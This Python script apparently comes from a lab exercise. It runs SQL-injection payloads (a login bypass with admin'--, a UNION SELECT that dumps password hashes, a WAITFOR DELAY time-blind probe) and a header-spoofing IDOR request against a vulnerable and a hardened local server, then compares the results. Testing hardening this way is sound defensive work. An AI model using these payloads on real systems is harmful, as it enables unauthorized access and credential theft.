import time
import requests

BASE_VULNERABLE = 'http://127.0.0.1:8000'
BASE_HARDENED = 'http://127.0.0.1:8001'

ATTACKS = {
    'V2_auth_bypass': {
        'method': 'POST',
        'path': "/login?username=admin'--&password=x",
        'success_check': lambda r: r.json().get('ok') is True,
    },
    'V1_union': {
        'method': 'GET',
        'path': "/products?search=xyz' UNION SELECT id, CONCAT(username,':',password_hash), 0 FROM dbo.users--",
        'success_check': lambda r: r.status_code == 200 and len(r.json()) > 0,
    },
    'V7_time_blind': {
        'method': 'GET',
        'path': "/tickets?subject=xyz' WAITFOR DELAY '0:0:2'--",
        'success_check': None,
    },
    'V4_idor': {
        'method': 'GET',
        'path': '/orders/1',
        'headers': {'X-User-Id': '999'},
        'success_check': lambda r: r.status_code == 200,
    },
}


def run(base_url, name, attack):
    url = base_url + attack['path']
    headers = attack.get('headers', {})
    try:
        start = time.time()
        if attack['method'] == 'POST':
            r = requests.post(url, headers=headers, timeout=10)
        else:
            r = requests.get(url, headers=headers, timeout=10)
        elapsed = time.time() - start
    except Exception as e:
        print('  [HATA]', name, base_url, '->', e)
        return {'name': name, 'success': False, 'elapsed': None}

    if attack['success_check'] is None:
        success = elapsed > 1.5
    else:
        try:
            success = attack['success_check'](r)
        except Exception as e:
            print('  [KONTROL HATASI]', name, base_url, '-> status=', r.status_code, 'body=', r.text[:150])
            success = False
    return {'name': name, 'success': success, 'elapsed': round(elapsed, 2), 'status': r.status_code}


def main():
    print('{:<18} {:<14} {:<16}'.format('Saldiri', 'Zafiyetli', 'Sertlestirilmis'))
    for name, attack in ATTACKS.items():
        v = run(BASE_VULNERABLE, name, attack)
        h = run(BASE_HARDENED, name, attack)
        v_res = 'BASARILI' if v['success'] else 'engellendi'
        h_res = 'BASARILI' if h['success'] else 'engellendi'
        print('{:<18} {:<14} {:<16}'.format(name, v_res, h_res))


if __name__ == '__main__':
    main()